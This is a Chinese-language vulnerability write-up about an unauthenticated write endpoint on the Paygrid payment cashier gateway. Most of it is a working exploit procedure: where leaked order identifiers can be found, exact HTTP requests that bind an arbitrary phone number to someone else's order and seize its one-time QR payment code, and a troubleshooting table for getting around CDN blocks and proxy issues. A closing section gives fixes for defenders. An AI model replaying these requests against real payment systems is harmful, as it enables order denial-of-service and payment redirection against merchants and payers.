# Paygrid 收银台网关 `/webh5/webH5/pakCollectionTrans` 未鉴权写订单（绑定付款人手机号 + 抢占收款码）

> 与同网关读侧条目 `paygrid-gateway-webh5-order-unauth-info-leak` 互补：那条只覆盖 `/pay` 未鉴权读，并明确注明三个 `*CollectionTrans*` 写面「未投递有效写请求」；本条是写面的实测利用。

## 0. 目标与指纹

| 项 | 值 |
|---|---|
| 收银台前端 | `https://<merchant>.paygrid.cloud/qr?orderMark=<MARK>&orderNo=<NO>` |
| 实际后端网关 | `https://gateway.paygrid.world` |
| 后端栈 | Tomcat（404 为 `HTTP Status 404 – Not Found`）+ JSON API |
| 响应信封 | `{"code":"0000","data":{...},"msg":"SUCCESS","signature":null}`，`signature` 恒 `null` |
| 真实路由前缀 | 双前缀 `/webh5/webH5/`（单层 `/webh5/pay`、目录根 `/webh5/` 均 404） |

网关按线路拆动作：`pakCollectionTrans`（巴基斯坦代收）、`collectionTrans`（通用代收）、`phlCollectionTrans`（菲律宾代收）；查询侧为 `pay` / `getOrderStatus` / `getPHLOrderStatus` / `gcashTocPayQuery`。

## 1. 前置条件

1. HTTPS 可达 `gateway.paygrid.world`；**无需账号 / Cookie / Access-Token / Authorization / 签名头**。
2. 一对**配套**的 `orderNo`（长数字）+ `orderMark`（短数字），两者明文出现在收银台跳转 URL：
   `https://<merchant>.paygrid.cloud/qr?orderMark=<MARK>&orderNo=<NO>`
   常见二次泄露面：商户下单响应里的 `THIRD_URL`、客服聊天、订单截图、浏览器历史、Referer、访问日志、订单回收站。
3. 一个未付订单（基线 `orderStatus` 为 `null`、`paymentInfo.mobile` 为 `null`）。
4. 本机若走 TUN/fake-IP/全局代理：curl 加 `--noproxy '*'`，python requests 用 `trust_env=False`；证书异常加 `-k`。

## 2. 取单与基线（合法入口）

用自有账号走商户下单接口拿 `THIRD_URL`（示例，字段名按实际平台改；`sign` 是平台侧 MD5 签名，不是网关的）：

```http
POST https://<merchant_site>/api/payment/recharge HTTP/1.1
Front-Host: <merchant_site>
Content-Type: application/json

{"channel_id":<CHANNEL_ID>,"money":<AMOUNT>,"payment_wallet_account":"","ts":<TS>,"sign":"<SIGN>"}
```

```json
{"code":1,"data":{"type":"THIRD_URL","content":{"url":"https://<merchant>.paygrid.cloud/qr?orderMark=<MARK>&orderNo=<NO>"}}}
```

基线读（证明该单未付、未绑定付款人，且读侧同样零鉴权）：

```http
POST /webh5/webH5/pay HTTP/1.1
Host: gateway.paygrid.world
Content-Type: application/json

{"orderNo":"<NO>","orderMark":"<MARK>"}
```

```json
{"code":"0000","data":{"merchantCode":"<MERCHANT_CODE>","outTradeNo":"<PLATFORM_TRADE_NO>",
 "payAmount":500.00,"orderStatus":null,
 "paymentInfo":{"paymentType":"PAY_LINK","mobile":null}}}
```

## 3. 未鉴权写：绑定手机号 + 生成收款码

```http
POST /webh5/webH5/pakCollectionTrans HTTP/1.1
Host: gateway.paygrid.world
Content-Type: application/json

{"orderNo":"<NO>","orderMark":"<MARK>","mobile":"<MOBILE>","payProductCode":"PAKQR"}
```

```json
{"code":"0000","msg":"SUCCESS","signature":null,
 "data":{"paymentInfo":{"paymentType":"PAY_QRCODE","paymentValue":"data:image/jpeg;base64,/9j/4AAQ..."}}}
```

写后免鉴权复读 `/pay`，写入已持久化：

```json
{"code":"0000","data":{"paymentInfo":{"mobile":"<MOBILE>","paymentType":"PAY_QRCODE"}}}
```

- 写前 `mobile=null` / `PAY_LINK`，写后 `mobile=<MOBILE>` / `PAY_QRCODE` —— 这是「写真的落库」而非仅回一张图。
- `payProductCode` 取值形如 `PAKQR`；其它线路动作还有 `PAKJAZZCASH`、`PAKEASYPAISA` 等（`/pay` 的 `paymentMethod[]` 会列出可用值）。

## 4. 一次性 / 抢占：阻断正常收款码生成

用同单换一个 `payProductCode` 再写：

```json
{"code":"4403","msg":"Order creation failed"}
```

说明该订单的收款码**只能生成一次**。攻击者先写，就把该单的收款码通道钉死：受害者此后打开收银台、换渠道都无法再生成自己的收款码（对平台表现为「支付失败/订单异常」）。这是本漏洞的实际危害点 —— **订单级 DoS + 付款对象篡改**。

## 5. 阴性对照（必做，排除 catch-all 假阳性）

| 请求 | 响应 | 含义 |
|---|---|---|
| `POST /webh5/webH5/pakCollectionTrans`，body `{}` | `9999 field 'orderMark' can't be empty` | 动作存在，参数校验先于鉴权 |
| `POST /webh5/webH5/collectionTrans`，body `{}` | `Phone format is incorrect` | 另一写面存在 |
| `POST /webh5/pay`（单层前缀） | `404` + 431B Tomcat 错误页 | 路径前缀错，非真实路由 |
| `POST /webh5/`（目录根） | `404` + 431B | 同上 |

另：`getOrderStatus` / `getPHLOrderStatus` / `gcashTocPayQuery` 空 body 均回 `field 'orderNo' can't be empty`；`cashierIncident` 空 body 直接 `0000 SUCCESS`（事件上报）。

## 6. 影响边界（如实记录）

**成立**：任何拿到 orderNo+orderMark 的一方，无需任何凭据即可
- 给订单绑定任意巴基斯坦手机号（付款人身份篡改）；
- 生成并劫持该单的 `PAY_QRCODE`（钱若真付，进的是被绑定的号码/二维码，而非原付款人）；
- 通过一次性锁抢占/阻断受害者正常收款码生成。

**不成立 / 不要夸大**：写后 `pay`、`getOrderStatus`、`gcashTocPayQuery` 恒返回 `"orderStatus":"PAYMENT_PROGRESS"`，无 `paidTime` / `txnId`，从未观测到 `PAYMENT_DONE`，平台侧订单仍 Unpaid、余额不变 —— **不能当免费充值/改单原语**。跨商户写入、orderNo 可枚举性均未验证。

## 7. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 404 + Tomcat 页 | 路径前缀错，必须双前缀 `/webh5/webH5/` |
| `code=9999` / 字段为空报错 | orderNo 与 orderMark 不配套，或字段名拼错 |
| `code=4403 Order creation failed` | 该单收款码已被生成过（一次性），换一张未付新单 |
| `Phone format is incorrect` | 走错动作（`collectionTrans`）或用非巴方格式号码；`pakCollectionTrans` 用 `03xxxxxxxxx` 形态 |
| 403 / 验证挑战页 | 前置代理或 CDN 拦截；换固定出口、加 `--noproxy '*'` |
| 连接超时 / TLS 错 | SNI 需钉域名，别裸 IP；中间人环境加 `-k` |

## 8. 处置建议（给防守方）

- 网关所有 `/webh5/webH5/*` 动作（尤其三个 `*CollectionTrans*`）强制服务端会话绑定：orderNo+orderMark 不能作为唯一凭据，需加一次性签名/短时 token；
- `pakCollectionTrans` 的 `mobile` 必须与订单创建时的付款人身份比对，不一致直接拒绝；
- 收款码生成改为幂等/可刷新，取消「只能生成一次」的隐式锁，避免被单次写入做成订单级 DoS；
- 收银台 URL 中的 orderNo/orderMark 改为短时有效并避免出现在 Referer/日志中。